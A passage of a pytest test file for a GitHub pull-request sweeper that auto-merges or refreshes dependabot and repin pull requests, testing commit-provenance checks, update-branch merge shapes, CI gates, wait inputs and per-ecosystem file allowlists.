    for minutes in ("", "0"):
        api = TagApi([ref("v1.10.0", "tag", "b" * 40)])
        code, slept = run_wait(monkeypatch, tmp_path, minutes, api)
        assert (code, slept, api.calls) == (0, [], [])


def test_an_unreadable_tag_waits_the_whole_cap(monkeypatch, tmp_path):
    code, slept = run_wait(monkeypatch, tmp_path, "45", TagApi([], broken=True))
    assert (code, slept) == (0, [45 * 60])


def test_a_bad_wait_input_reds_before_any_read_or_sleep(monkeypatch, tmp_path, capsys):
    api = TagApi([ref("v1.10.0", "tag", "b" * 40)])
    code, slept = run_wait(monkeypatch, tmp_path, "61", api)
    assert (code, slept, api.calls) == (1, [], [])
    assert "::error::" in capsys.readouterr().err


def test_the_workflow_takes_a_wait_input_and_waits_before_it_evaluates():
    wf = workflow()
    wait = wf[True]["workflow_dispatch"]["inputs"]["wait_minutes"]
    assert wait["type"] == "string" and wait["default"] == "0"
    assert wf["jobs"]["evaluate"]["needs"] == "wait"
    names = [s.get("id") for s in steps("wait")]
    step = steps("wait")[names.index("wait")]
    assert step["env"]["WAIT_MINUTES"] == "${{ inputs.wait_minutes }}"
    assert step["run"].strip() == 'python3 -E -s scripts/sweep.py wait --owner "$OWNER"'
    assert "wait" not in [s.get("id") for s in steps("evaluate")]
    # The input reaches the shell through env only, never templated into a run block.
    for job in wf["jobs"].values():
        for s in job["steps"]:
            assert "inputs." not in s.get("run", "")


def test_the_wait_job_holds_no_concurrency_group_and_writes_nothing():
    """YAADGAAR 468 review. A waiting run must not hold `sweep`: the next tag's
    dispatched run would go pending, and a cron would cancel it."""
    job = workflow()["jobs"]["wait"]
    assert "concurrency" not in job
    assert "needs" not in job
    assert job["permissions"] == {"contents": "read"}
    assert mints("wait") == []


def test_two_runs_never_act_on_one_repository_at_once():
    assert workflow()["jobs"]["act"]["concurrency"] == {
        "group": "sweep-act-${{ matrix.repo }}", "cancel-in-progress": False}


def test_the_wait_job_has_time_for_the_longest_wait():
    assert workflow()["jobs"]["wait"]["timeout-minutes"] >= sweep.MAX_WAIT_MINUTES + 1
    assert workflow()["jobs"]["evaluate"]["timeout-minutes"] <= 20




# --------------------------------------------------------------------------
# ADR-1106: dependabot and repin pull requests
# --------------------------------------------------------------------------
#
# Recorded read-only on 2026-10-31, each normalised as its `__about__` lists:
#
#   task-106     dependabot, one verified dependabot commit, up to date, green:
#                the merge baseline. Its timeline holds dependabot's own
#                force-push (a rebase dependabot made of its own accord).
#   gateway-159  dependabot, green, but carrying m-agahi's merge commit from a
#                merge-method update-branch: B3 leaves it for a person.
#   gateway-160  repin, really BEHIND, green. Its commit is the App's unsigned
#                `git push`, so B3 leaves it for a person; `signed` shows what
#                an API-made repin commit would be.
#
# `up_to_date` moves the base ref back to the pull request's own `base.sha`;
# `behind` moves it on. Neither touches a commit.

# The bot fixtures were recorded on 2026-10-31, after the adoption suite's NOW.
BOT_NOW = datetime.datetime(2026, 11, 1, 12, 0, tzinfo=datetime.timezone.utc)


class BotCase(Case):
    def judge(self, cfg=None, now=BOT_NOW):
        return sweep.judge(Fake(self.data), OWNER, self.repo, self.n, cfg or classes(), now)

    @property
    def activity(self):
        return self.one(rf"^{self.r}/activity\?")


DEPENDABOT_BRANCH = "dependabot/cargo/minor-and-patch-3a28fe187f"
REPIN_BRANCH = "repin/dial-v0.2.28_lifecycle-v0.3.4_telemetry-v0.2.9"


def up_to_date(case):
    base = case.pr["base"]["sha"]
    old = case.compare
    case.data[f"{case.r}/git/ref/heads/main"]["object"]["sha"] = base
    case.tip = base
    case.data[f"{case.r}/compare/{base}...{case.head}"] = dict(old, status="ahead", behind_by=0)
    return case


def behind(case):
    """Behind the base by one commit, as GitHub reports it once the base does not
    require up-to-date branches: `mergeable_state` `clean` (chart#84 and
    iam-db#127, measured 2026-11-01 after strict was turned off)."""
    tip = "9" * 40
    old = case.compare
    case.data[f"{case.r}/git/ref/heads/main"]["object"]["sha"] = tip
    case.data[f"{case.r}/compare/{tip}...{case.head}"] = dict(old, status="diverged", behind_by=1)
    case.tip = tip
    case.pr["mergeable_state"] = "clean"
    return case


RULES = "rules/branches/main?per_page=100"


def rules(case):
    return case.data[f"{case.r}/{RULES}"]


def strict(case):
    """The base requires up-to-date branches again: GitHub calls a behind pull
    request `behind` (gateway#160 as recorded on 2026-10-31, strict on)."""
    for rule in rules(case):
        if rule["type"] == "required_status_checks":
            rule["parameters"]["strict_required_status_checks_policy"] = True
    case.pr["mergeable_state"] = "behind"
    return case


def signed(case):
    """The repin commit as the API would make it: verified, committed by web-flow."""
    for c in case.commits:
        if c["author"]["id"] == BOT:
            c["commit"]["verification"]["verified"] = True
            c["committer"] = {"id": WEB_FLOW, "login": "web-flow"}
    return case


def dependabot_merge():
    return BotCase("task-106")


def dependabot_behind():
    return behind(BotCase("task-106"))


def repin_merge():
    return signed(up_to_date(BotCase("gateway-160")))


def test_the_bot_baselines_are_what_they_say():
    assert dependabot_merge().compare["status"] == "ahead"
    assert len(dependabot_merge().commits) == 1
    case = BotCase("gateway-160")
    assert case.compare["status"] == "diverged" and case.compare["behind_by"] == 1
    assert [len(c["parents"]) for c in BotCase("gateway-159").commits] == [1, 2]


@pytest.mark.parametrize("make, kind, branch", [
    (dependabot_merge, "dependabot", DEPENDABOT_BRANCH),
    (repin_merge, "repin", REPIN_BRANCH),
])
def test_an_up_to_date_green_bot_pull_request_is_merged(make, kind, branch):
    got = make().judge()
    assert got["action"] == "merge", got
    assert (got["kind"], got["branch"]) == (kind, branch)


# ADR-1119 (supersedes ADR-1109): a BEHIND bot pull request is never merged. One
# that passes every other gate is brought up to date with update-branch, and a
# later run merges it once CI is green on the new head (Max, 2026-11-01).


def refreshed(got, behind_by=1):
    assert got["action"] == "refresh", got
    assert got["reason"].startswith(f"U: behind base by {behind_by}; brought up to date"), got
    return got


def test_a_behind_green_dependabot_pull_request_is_refreshed_never_merged():
    got = refreshed(dependabot_behind().judge())
    assert got["kind"] == "dependabot"
    assert "merges after CI on the new head" in got["reason"]


def test_a_behind_signed_repin_pull_request_is_refreshed_never_merged():
    got = refreshed(signed(behind(BotCase("gateway-160"))).judge())
    assert got["kind"] == "repin"


def test_the_recorded_behind_repin_pull_request_is_refreshed_whatever_github_calls_it():
    """gateway#160 as recorded under strict: `mergeable_state` `behind`. Neither
    the rule nor GitHub's state is read any more: behind is a refresh."""
    case = signed(BotCase("gateway-160"))
    assert case.pr["mergeable_state"] == "behind"
    refreshed(strict(case).judge())


@pytest.mark.parametrize("state", ["clean", "behind", "blocked", "dirty", "unknown", "unstable",
                                   "has_hooks", "draft", None, "", 7])
def test_a_behind_bot_pull_request_is_never_merged_whatever_github_calls_it(state):
    """ADR-0645: the old U5 admitted a behind merge on `clean`; no state does now."""
    case = dependabot_behind()
    case.pr["mergeable_state"] = state
    refreshed(case.judge())


@pytest.mark.parametrize("make", [dependabot_behind, lambda: signed(behind(BotCase("gateway-160")))])
def test_a_behind_bot_pull_request_reads_no_rules_and_is_refreshed_on_a_strict_base_too(make):
    case = strict(make())
    del case.data[f"{case.r}/{RULES}"]
    refreshed(case.judge())


def test_the_refresh_is_due_when_ci_and_the_soak_on_the_new_head_should_be_done():
    """ADR-1108's follow-up: the refresh push restarts B10 (it is the newest ref
    update), so the row is due after the longer of CI and the bot soak."""
    got = dependabot_behind().judge()
    assert got["due"] == BOT_NOW + max(datetime.timedelta(minutes=sweep.REFRESH_WAIT_MINUTES),
                                       datetime.timedelta(hours=classes()["sweep"]["bot_soak_hours"]))
    assert sweep.follow_up([got], BOT_NOW, 0) == 31
    got = dependabot_behind().judge(cfg=classes(bot_soak_hours=0.1))
    assert got["due"] == BOT_NOW + datetime.timedelta(minutes=sweep.REFRESH_WAIT_MINUTES)
    assert sweep.follow_up([got], BOT_NOW, 0) == 16


def test_a_behind_bot_pull_request_is_refreshed_only_by_its_number_and_judged_head():
    case = dependabot_behind()
    got = case.judge()
    assert (got["n"], got["head"]) == (106, case.head)


def test_an_up_to_date_bot_pull_request_reads_no_rules():
    """The up-to-date path is unchanged: GitHub's merge is the gate there."""
    case = dependabot_merge()
    del case.data[f"{case.r}/{RULES}"]
    assert case.judge()["action"] == "merge"


def test_a_major_dependabot_bump_qualifies_like_any_other():
    case = dependabot_merge()
    case.pr["title"] = "build(deps): bump tokio from 1.54.1 to 2.0.0"
    assert case.judge()["action"] == "merge"


@pytest.mark.parametrize("make, change, code", [
    (dependabot_merge, lambda c: c.pr["user"].update(id=12345), "P1"),
    (dependabot_merge, lambda c: c.pr["user"].update(type="User"), "P1"),
    (dependabot_merge, lambda c: c.pr["user"].update(login="someone"), "P1"),
    (dependabot_merge, lambda c: c.pr["head"].update(ref="feature/dependabot-looking"), "P1"),
    (repin_merge, lambda c: c.pr["user"].update(id=12345, login="someone", type="User"), "P1"),
    # the App's own pull request on another branch is judged as an adoption one
    (repin_merge, lambda c: c.pr["head"].update(ref="repin/../main"), "P2"),
    (repin_merge, lambda c: c.pr["head"].update(ref="dependabot/cargo/x"), "P2"),
    (dependabot_merge, lambda c: c.pr["head"]["repo"].update(full_name="someone/task"), "B2"),
    (dependabot_merge, lambda c: c.pr["base"].update(ref="release"), "B2"),
    (dependabot_merge, lambda c: c.pr.update(state="closed"), "B2"),
    (dependabot_merge, lambda c: c.pr.update(draft=True), "B2"),
    (dependabot_merge, lambda c: c.pr.update(locked=True), "B2"),
    (dependabot_merge, lambda c: c.pr["labels"].append({"name": "no-auto-merge"}), "B2"),
    (dependabot_merge, lambda c: c.meta.update(private=True), "R1"),
    (dependabot_merge, lambda c: c.meta.update(archived=True), "R3"),
    (dependabot_merge, lambda c: c.meta.update(fork=True), "R3"),
    (dependabot_merge, lambda c: c.meta.update(owner={"login": "someone"}), "R3"),
    (dependabot_merge, lambda c: c.reviews.append({"state": "CHANGES_REQUESTED"}), "P5"),
    (dependabot_merge, lambda c: c.data["graphql"]["data"]["repository"]["pullRequest"]
     ["reviewThreads"].update(totalCount=1, nodes=[{"isResolved": False}]), "P5"),
])
def test_a_bot_pull_request_that_is_not_admitted_is_skipped(make, change, code):
    case = make()
    change(case)
    skipped(case, code)


def test_an_excluded_repository_is_skipped_for_bot_pull_requests_too():
    skipped(dependabot_merge(), "R2: excluded", classes(exclude={"task": "a reason"}))


def test_a_bot_pull_request_needs_no_class_topic_and_is_not_exempted():
    case = dependabot_merge()
    case.meta["topics"] = []
    assert case.judge()["action"] == "merge"
    meta = dict(case.meta, name="actions")  # exempt from ADOPTION, not from this
    assert sweep.check_bot_repo(meta, OWNER, classes()) is None


# B3, PROVENANCE: every commit the bot's, verified, committed by GitHub; no merge


def extra(case, **fields):
    c = copy.deepcopy(case.commits[-1])
    c.update(sha="e" * 40, **fields)
    case.commits.insert(0, c)


@pytest.mark.parametrize("make, change", [
    # the bot's id alone is an email match: it needs GitHub's proof too
    (dependabot_merge, lambda c: c.commits[0]["commit"]["verification"].update(verified=False)),
    (dependabot_merge, lambda c: c.commits[0].update(committer={"id": DEPENDABOT})),
    (dependabot_merge, lambda c: c.commits[0].update(committer={"id": 7})),
    (dependabot_merge, lambda c: c.commits[0].update(committer=None)),
    (repin_merge, lambda c: c.commits[0]["commit"]["verification"].update(verified=False)),
    (repin_merge, lambda c: c.commits[0].update(committer={"id": BOT, "login": "yadgarhq-bot[bot]"})),
    # another author, however well signed
    (dependabot_merge, lambda c: c.commits[0].update(author={"id": 7, "login": "x", "type": "User"})),
    (dependabot_merge, lambda c: c.commits[0].update(author=None)),
    (dependabot_merge, lambda c: c.commits[0]["author"].update(type="User")),
    (repin_merge, lambda c: c.commits[0]["author"].update(id=DEPENDABOT)),
    (dependabot_merge, lambda c: extra(c, author={"id": BOT, "login": "yadgarhq-bot[bot]",
                                                  "type": "Bot"})),
    # a merge commit, even the bot's own, verified and GitHub-committed
    (dependabot_merge, lambda c: extra(c, parents=[{"sha": "1" * 40}, {"sha": "2" * 40}])),
    (dependabot_merge, lambda c: c.commits[0].update(parents=[{"sha": "1" * 40}, {"sha": "2" * 40}])),
    (dependabot_merge, lambda c: c.commits[0].update(parents=[])),
    # the head is the last commit
    (dependabot_merge, lambda c: c.commits[-1].update(sha="a" * 40)),
    (dependabot_merge, lambda c: c.commits.clear()),
    # a force-push by anyone but the bot
    (dependabot_merge, lambda c: c.timeline.append(
        {"event": "head_ref_force_pushed", "actor": {"id": 7}})),
    (repin_merge, lambda c: c.timeline.append(
        {"event": "head_ref_force_pushed", "actor": {"id": DEPENDABOT}})),
])
def test_a_commit_without_the_bots_provenance_is_skipped(make, change):
    case = make()
    change(case)
    skipped(case, "B3")


def test_a_recorded_person_s_merge_commit_is_left_for_a_person():
    """gateway#159 as it really was: green, mergeable, and one verified web-flow
    merge commit by m-agahi. A merge can carry any edit (conflict resolution)."""
    case = BotCase("gateway-159")
    assert case.pr["user"]["id"] == DEPENDABOT
    skipped(case, "B3")


# ADR-1119: the ONE merge commit B3 admits is the sweeper's own update-branch.
# Its shape is measured from gateway#159, where m-agahi's update-branch made a
# verified, web-flow-committed commit with parents [the previous head, the base
# tip] and the message `Merge branch 'main' into <head ref>`, and the activity
# API recorded a `push` by m-agahi to that sha. `app_refreshed` is that very
# recording with the author and the pusher swapped to the App: CONSTRUCTED, as
# the App's own author and pusher on an update-branch are not yet measured.

APP_USER = {"id": BOT, "login": "yadgarhq-bot[bot]", "type": "Bot"}


def app_refreshed():
    case = BotCase("gateway-159")
    case.commits[1]["author"] = dict(APP_USER)
    case.activity[0]["actor"] = {"id": BOT, "login": "yadgarhq-bot[bot]"}
    return case


def test_the_sweepers_update_branch_commit_is_admitted_in_its_exact_shape():
    """The companion assertion (ADR-0646): the pristine App shape is admitted,
    so every refusal below is the one conjunct each mutates."""
    case = app_refreshed()
    merge = case.commits[1]
    assert [p["sha"] for p in merge["parents"]] == [case.commits[0]["sha"], case.tip]
    assert merge["commit"]["message"] == f"Merge branch 'main' into {case.pr['head']['ref']}"
    got = case.judge()
    assert got["action"] == "merge", got


def foreign_parent(case):
    """The second parent is not on the base: a merge of some other branch."""
    other = "1" * 40
    case.commits[1]["parents"][1]["sha"] = other
    case.data[f"{case.r}/compare/{other}...{case.tip}"] = {"status": "diverged", "ahead_by": 1,
                                                           "behind_by": 1}


@pytest.mark.parametrize("change", [
    # another author: a person, dependabot itself, anyone
    lambda c: c.commits[1].update(author={"id": 64974579, "login": "m-agahi", "type": "User"}),
    lambda c: c.commits[1].update(author={"id": DEPENDABOT, "login": "dependabot[bot]", "type": "Bot"}),
    lambda c: c.commits[1]["author"].update(type="User"),
    lambda c: c.commits[1].update(author=None),
    # not GitHub's own commit
    lambda c: c.commits[1].update(committer={"id": BOT, "login": "yadgarhq-bot[bot]"}),
    lambda c: c.commits[1]["commit"]["verification"].update(verified=False),
    # not exactly two parents, the first the previous head, the second on the base
    lambda c: c.commits[1]["parents"].append({"sha": "2" * 40}),
    lambda c: c.commits[1]["parents"].reverse(),
    lambda c: c.commits[1]["parents"][0].update(sha="3" * 40),
    foreign_parent,
    lambda c: c.commits[1]["parents"][1].update(sha="not a sha"),
    # not GitHub's update-branch message
    lambda c: c.commits[1]["commit"].update(message="Merge branch 'other' into "
                                            + c.pr["head"]["ref"]),
    lambda c: c.commits[1]["commit"].update(message="Merge branch 'main' into main"),
    lambda c: c.commits[1]["commit"].update(message=c.commits[1]["commit"]["message"] + "\n\nedit"),
    # a merge commit first: there is no bot commit for it to refresh
    lambda c: c.commits.pop(0),
])
def test_a_foreign_two_parent_commit_is_refused(change):
    case = app_refreshed()
    change(case)
    got = case.judge()
    assert got["action"] == "skip", got
    assert got["reason"].startswith("B3"), got["reason"]


def test_an_unreadable_ancestry_of_the_second_parent_is_refused():
    case = app_refreshed()
    del case.data[f"{case.r}/compare/{case.tip}...{case.tip}"]
    assert case.judge()["action"] == "skip"


def test_an_admitted_update_branch_commit_still_needs_its_push_to_be_the_apps():
    """B9 binds the App's push to the commit B3 admitted. m-agahi pushing the
    App-shaped commit, or the App pushing anything else, is refused."""
    case = app_refreshed()
    case.activity[0]["actor"] = {"id": 64974579, "login": "m-agahi"}
    skipped(case, "B9")
    case = dependabot_merge()
    case.activity.insert(0, {"activity_type": "push", "actor": {"id": BOT}, "after": case.head,
                             "timestamp": "2026-10-31T22:00:00Z"})
    skipped(case, "B9")
    case = app_refreshed()
    case.activity[0]["activity_type"] = "force_push"
    skipped(case, "B9")


def test_a_dependabot_push_of_an_admitted_refresh_sha_is_refused():
    """Mutant M7 (yaadgaar 518 g). B9 admits an update-branch sha only as the
    App's push: dependabot pushing the very sha B3 admitted is not the App's
    refresh, whatever the commit says."""
    case = app_refreshed()
    case.activity[0]["actor"] = {"id": DEPENDABOT, "login": "dependabot[bot]"}
    skipped(case, "B9")


# yaadgaar 518 (f). Dependabot RECREATES its branch (a force-push of a fresh
# commit) after the sweeper refreshed it. The App's update-branch push stays in
# the activity API, but its `after` is no longer among the pull request's
# commits, so B3 never admitted it and B9 refused the branch for good. Such an
# ORPHANED App push is admitted only when its `after`, re-read by sha, has the
# exact update-branch shape: App author (type Bot), verified, `web-flow`
# committer, two parents, the first the branch tip the push moved (the older
# activity event's `after`), the second on the base, and GitHub's message.

ORPHAN = "4" * 40
OLD_BASE = "e" * 40


def orphaned():
    """task-106 with a refresh that a dependabot recreate then orphaned."""
    case = dependabot_merge()
    created = case.activity[-1]["after"]
    case.activity.insert(1, {"activity_type": "push", "actor": {"id": BOT, "login": "yadgarhq-bot[bot]"},
                             "after": ORPHAN, "timestamp": "2026-10-31T10:00:00Z"})
    case.data[f"{case.r}/commits/{ORPHAN}"] = {
        "sha": ORPHAN, "author": dict(APP_USER), "committer": {"id": WEB_FLOW, "login": "web-flow"},
        "commit": {"verification": {"verified": True},
                   "message": f"Merge branch 'main' into {DEPENDABOT_BRANCH}"},
        "parents": [{"sha": created}, {"sha": OLD_BASE}]}
    case.data[f"{case.r}/compare/{OLD_BASE}...{case.tip}"] = {"status": "ahead", "ahead_by": 3,
                                                              "behind_by": 0}
    return case


def orphan(case):
    return case.data[f"{case.r}/commits/{ORPHAN}"]


def test_an_orphaned_app_refresh_push_in_the_exact_update_branch_shape_is_admitted():
    """The companion assertion (ADR-0646): every refusal below mutates one conjunct."""
    case = orphaned()
    assert ORPHAN not in {c["sha"] for c in case.commits}
    api = Fake(case.data)
    got = sweep.judge(api, OWNER, case.repo, case.n, classes(), BOT_NOW)
    assert got["action"] == "merge", got
    assert f"{case.r}/commits/{ORPHAN}" in api.reads  # re-read by sha, not trusted from the list


@pytest.mark.parametrize("change", [
    # not the App's commit
    lambda c: orphan(c).update(author={"id": 64974579, "login": "m-agahi", "type": "User"}),
    lambda c: orphan(c).update(author={"id": DEPENDABOT, "login": "dependabot[bot]", "type": "Bot"}),
    lambda c: orphan(c)["author"].update(type="User"),
    lambda c: orphan(c).update(author=None),
    # not GitHub's own commit
    lambda c: orphan(c).update(committer={"id": BOT, "login": "yadgarhq-bot[bot]"}),
    lambda c: orphan(c)["commit"]["verification"].update(verified=False),
    # not exactly two parents, the first the tip the push moved, the second on the base
    lambda c: orphan(c)["parents"].pop(),
    lambda c: orphan(c)["parents"].append({"sha": "2" * 40}),
    lambda c: orphan(c)["parents"].reverse(),
    lambda c: orphan(c)["parents"][0].update(sha="3" * 40),
    lambda c: c.data[f"{c.r}/compare/{OLD_BASE}...{c.tip}"].update(status="diverged", behind_by=1),
    lambda c: orphan(c)["parents"][1].update(sha="not a sha"),
    lambda c: (orphan(c)["parents"][0].update(sha=None), c.activity[2].update(after=None)),
    # not GitHub's update-branch message
    lambda c: orphan(c)["commit"].update(message=f"Merge branch 'other' into {DEPENDABOT_BRANCH}"),
    lambda c: orphan(c)["commit"].update(message="Merge branch 'main' into main"),
    lambda c: orphan(c)["commit"].update(
        message=f"Merge branch 'main' into {DEPENDABOT_BRANCH}\n\nedit"),
    # the re-read is not that commit
    lambda c: orphan(c).update(sha="5" * 40),
    # not the App's plain push
    lambda c: c.activity[1].update(activity_type="force_push"),
    lambda c: c.activity[1]["actor"].update(id=64974579, login="m-agahi"),
    lambda c: c.activity[1].update(after="not a sha"),
    # no older ref update for the first parent to be
    lambda c: c.activity.pop(),
])
def test_an_orphaned_app_push_that_deviates_in_any_way_is_refused(change):
    case = orphaned()
    change(case)
    skipped(case, "B9")


@pytest.mark.parametrize("change", [
    lambda c: orphan(c)["commit"].pop("verification"),
    lambda c: c.data.pop(f"{c.r}/compare/{OLD_BASE}...{c.tip}"),
    lambda c: c.data.pop(f"{c.r}/commits/{ORPHAN}"),
])
def test_an_orphaned_app_push_whose_commit_or_ancestry_cannot_be_read_is_refused(change):
    """An unreadable re-read fails closed: a skip, never a merge."""
    case = orphaned()
    change(case)
    assert case.judge()["action"] == "skip"


def test_an_orphaned_app_push_admits_nothing_else():
    """The orphan path widens B9 for the App's push only: a branch deletion, a
    stranger's push and a non-head newest event are refused as before."""
    case = orphaned()
    case.activity.insert(1, {"activity_type": "branch_deletion", "actor": {"id": DEPENDABOT},
                             "after": "0" * 40, "timestamp": "2026-10-31T11:00:00Z"})
    skipped(case, "B9")
    case = orphaned()
    case.activity.insert(0, {"activity_type": "push", "actor": {"id": BOT}, "after": ORPHAN,
                             "timestamp": "2026-10-31T23:00:00Z"})
    skipped(case, "B9")


def test_a_merge_commit_that_edits_a_file_outside_the_ecosystem_is_refused_by_b8():
    """After update-branch the merge base is the base tip, so an edit the merge
    carries to a file outside the ecosystem's allowlist is a changed file B8
    refuses. B8 judges paths, not contents: an edit inside an admitted file is
    the App-key residual `check_bot_commits` names."""
    case = app_refreshed()
    listing = case.data[f"{case.r}/pulls/159/files?per_page=100"]
    listing.append({"filename": "src/main.rs", "status": "modified"})
    case.pr["changed_files"] = len(listing)
    skipped(case, "B8")


def unit_commits(kind="dependabot", merges=1):
    bot = DEPENDABOT if kind == "dependabot" else BOT
    out = [{"sha": "a" * 40, "author": {"id": bot, "type": "Bot"}, "committer": {"id": WEB_FLOW},
            "commit": {"verification": {"verified": True}, "message": "build(deps): bump x"},
            "parents": [{"sha": "0" * 40}]}]
    for i in range(merges):
        out.append({"sha": str(5 + i) * 40, "author": dict(APP_USER), "committer": {"id": WEB_FLOW},
                    "commit": {"verification": {"verified": True},
                               "message": "Merge branch 'main' into feature/x"},
                    "parents": [{"sha": out[-1]["sha"]}, {"sha": "b" * 40}]})
    return out


@pytest.mark.parametrize("kind", ["dependabot", "repin"])
def test_one_update_branch_commit_per_refresh_is_admitted_for_either_bot(kind):
    commits = unit_commits(kind, merges=2)
    subject, refreshes = sweep.check_bot_commits(commits, [], kind, commits[-1]["sha"], "main",
                                                 "feature/x", lambda sha: sha == "b" * 40)
    assert subject == "build(deps): bump x"
    assert refreshes == {"5" * 40, "6" * 40}
    with pytest.raises(sweep.Skip, match="B3"):
        sweep.check_bot_commits(commits, [], kind, commits[-1]["sha"], "main", "feature/x",
                                lambda sha: False)


def test_a_merge_commit_is_never_the_first_commit_even_naming_itself_its_parent():
    """The `i > 0` conjunct alone: a lone merge commit whose first parent names
    itself would otherwise match "the commit before it" through index -1."""
    [merge] = unit_commits()[1:]
    merge["parents"][0]["sha"] = merge["sha"]
    with pytest.raises(sweep.Skip, match="B3"):
        sweep.check_bot_commits([merge], [], "dependabot", merge["sha"], "main", "feature/x",
                                lambda sha: True)


def test_the_ancestry_is_asked_only_for_a_merge_commits_second_parent():
    asked = []
    commits = unit_commits()
    sweep.check_bot_commits(commits, [], "dependabot", commits[-1]["sha"], "main", "feature/x",
                            lambda sha: asked.append(sha) or True)
    assert asked == ["b" * 40]


def test_the_recorded_unsigned_repin_commit_is_left_for_a_person():
    """repin.yaml pushes with git: unsigned, committed by the App."""
    case = up_to_date(BotCase("gateway-160"))
    assert case.commits[0]["commit"]["verification"]["verified"] is False
    skipped(case, "B3")
    assert signed(case).judge()["action"] == "merge"


def test_the_bots_own_force_push_is_accepted():
    case = dependabot_merge()
    assert any(e["event"] == "head_ref_force_pushed" for e in case.timeline)
    assert case.judge()["action"] == "merge"


# V and U: red, pending or conflicting is left alone


@pytest.mark.parametrize("make", [dependabot_merge, dependabot_behind])
@pytest.mark.parametrize("change, code", [
    (lambda c: [c.checks["check_runs"].remove(r) for r in
                [r for r in c.checks["check_runs"] if r["name"] == "ci / passed"]], "V1"),
    (lambda c: c.checks["check_runs"][[r["name"] for r in c.checks["check_runs"]]
                                      .index("ci / passed")].update(conclusion="failure"), "V1"),
    (lambda c: c.checks["check_runs"][[r["name"] for r in c.checks["check_runs"]]
                                      .index("ci / passed")].update(status="in_progress",
                                                                     conclusion=None), "V1"),
    (lambda c: [r["app"].update(id=99) for r in c.checks["check_runs"]
                if r["name"] == "ci / passed"], "V2"),
    (lambda c: [w.update(head_branch="main") for w in c.runs["workflow_runs"]], "V2"),
    (lambda c: [w.update(event="pull_request_target") for w in c.runs["workflow_runs"]], "V2"),
    (lambda c: c.pr.update(mergeable=None), "U3"),
    (lambda c: c.pr.update(mergeable=False), "U3"),
])
def test_a_bot_pull_request_that_is_red_pending_or_conflicting_is_left_alone(make, change, code):
    case = make()
    change(case)
    skipped(case, code)


def test_a_bot_pull_request_needs_no_precommit_check():
    case = dependabot_merge()
    for r in case.checks["check_runs"]:
        if r["name"] == "ci / precommit":
            r["conclusion"] = "skipped"
    assert case.judge()["action"] == "merge"


def test_the_producers_bot_pull_request_reads_ci_self():
    assert sweep.ci_shape("actions") == (".github/workflows/ci-self.yaml", None)
    assert sweep.ci_shape("task") == (sweep.CI_WORKFLOW, sweep.CI_PR)


def test_a_bot_pull_request_whose_base_sha_is_stale_is_not_merged():
    case = dependabot_merge()
    case.pr["base"]["sha"] = "a" * 40
    skipped(case, "U2")


def test_a_compare_neither_ahead_nor_behind_is_skipped():
    case = dependabot_merge()
    case.compare["status"] = "identical"
    skipped(case, "U1")


# the act legs


def bot_act(case, action, kind, **fake):
    writes = []
    done = sweep.act(Fake(case.data, writes), Fake(case.data, writes, **fake), OWNER, case.repo,
                     case.n, case.head, action, classes(), BOT_NOW, kind)
    return done, writes


def test_a_bot_merge_squashes_at_the_head_and_deletes_the_branch():
    """The title is the bot's own commit subject (B3 proved the bot wrote it),
    never the editable pull request title; the message is fixed text."""
    case = dependabot_merge()
    done, writes = bot_act(case, "merge", "dependabot")
    assert done.startswith("merged yadgarhq/task#106")
    assert writes == [
        ("merge", OWNER, "task", 106, {
            "merge_method": "squash", "sha": case.head,
            "commit_title": "build(deps): bump tokio (#106)",
            "commit_message": sweep.BOT_MESSAGE}),
        ("delete", OWNER, "task", DEPENDABOT_BRANCH),
    ]


def test_an_edited_bot_pull_request_cannot_write_history():
    """Adversarial review F1. A person edits the body and the title of a bot
    pull request; the body gate skips bots, so a `feat!` bullet would reach
    `derive` and cut a major tag. Neither edit reaches the merge payload."""
    case = dependabot_merge()
    case.pr["body"] = "- feat!: x\n- feat: y\n"
    case.pr["title"] = "feat!: drop everything"
    _, writes = bot_act(case, "merge", "dependabot")
    payload = writes[0][4]
    assert "feat" not in payload["commit_message"] and "feat" not in payload["commit_title"]
    assert payload["commit_message"] == sweep.BOT_MESSAGE
    import pr_body
    assert pr_body.commit_entries(pr_body.body_lines(
        f"{payload['commit_title']}\n\n{payload['commit_message']}")) == ([], [], [])


@pytest.mark.parametrize("message", ["", "\n\nbody", 7, None, "x" * 300])
def test_a_bot_commit_subject_that_cannot_be_a_title_is_skipped(message):
    case = dependabot_merge()
    case.commits[0]["commit"]["message"] = message
    skipped(case, "B7")


def test_a_repin_merge_title_is_the_repin_commit_subject():
    _, writes = bot_act(repin_merge(), "merge", "repin")
    assert writes[0][4]["commit_title"] == "chore(deps): re-pin dial, lifecycle, telemetry (#160)"


# F3: the files a bot pull request may change, by ecosystem


def files(case):
    return case.data[f"{case.r}/pulls/{case.n}/files?per_page=100"]


def with_files(case, names, status="modified"):
    files(case)[:] = [{"filename": n, "status": status} for n in names]
    case.pr["changed_files"] = len(names)
    return case


def as_ecosystem(case, eco):
    branch = f"dependabot/{eco}/x-1"
    old = case.pr["head"]["ref"]
    case.data[f"{case.r}/activity?ref=refs/heads/{branch}&per_page=100"] = case.data.pop(
        f"{case.r}/activity?ref=refs/heads/{old}&per_page=100")
    case.pr["head"]["ref"] = branch
    for w in case.runs["workflow_runs"]:
        w["head_branch"] = branch
    return case


@pytest.mark.parametrize("eco, names", [
    ("cargo", ["Cargo.lock"]),
    ("cargo", ["Cargo.toml", "Cargo.lock", "crates/a/Cargo.toml"]),
    ("github_actions", [".github/workflows/ci.yaml", ".github/workflows/release.yml"]),
    ("github_actions", ["action.yml", "hooks/thing/action.yaml"]),
    ("docker", ["Dockerfile", "containers/rust-build/Containerfile", "x/Dockerfile.dev"]),
])
def test_an_ecosystem_s_own_files_are_admitted(eco, names):
    case = with_files(as_ecosystem(dependabot_merge(), eco), names)
    assert case.judge()["action"] == "merge"


@pytest.mark.parametrize("eco, names", [
    ("cargo", ["Cargo.lock", "src/main.rs"]),
    ("cargo", [".github/workflows/ci.yaml"]),
    ("cargo", ["Cargo.lock.bak"]),
    ("github_actions", [".github/workflows/sub/ci.yaml"]),
    ("github_actions", [".github/workflows/ci.sh"]),
    ("github_actions", ["Cargo.lock"]),
    ("github_actions", [".github/dependabot.yml"]),
    ("docker", ["Cargo.toml"]),
    ("docker", ["notDockerfile"]),
    # ecosystems no yadgarhq dependabot.yml uses are left for a person
    ("pip", ["requirements.txt"]),
    ("npm_and_yarn", ["package.json"]),
    ("gomod", ["go.mod"]),
])
def test_a_file_outside_the_ecosystem_is_skipped(eco, names):
    case = with_files(as_ecosystem(dependabot_merge(), eco), names)
    skipped(case, "B8")


@pytest.mark.parametrize("names", [["Cargo.lock", "src/lib.rs"], [".github/workflows/ci.yaml"],
                                   ["Containerfile"]])
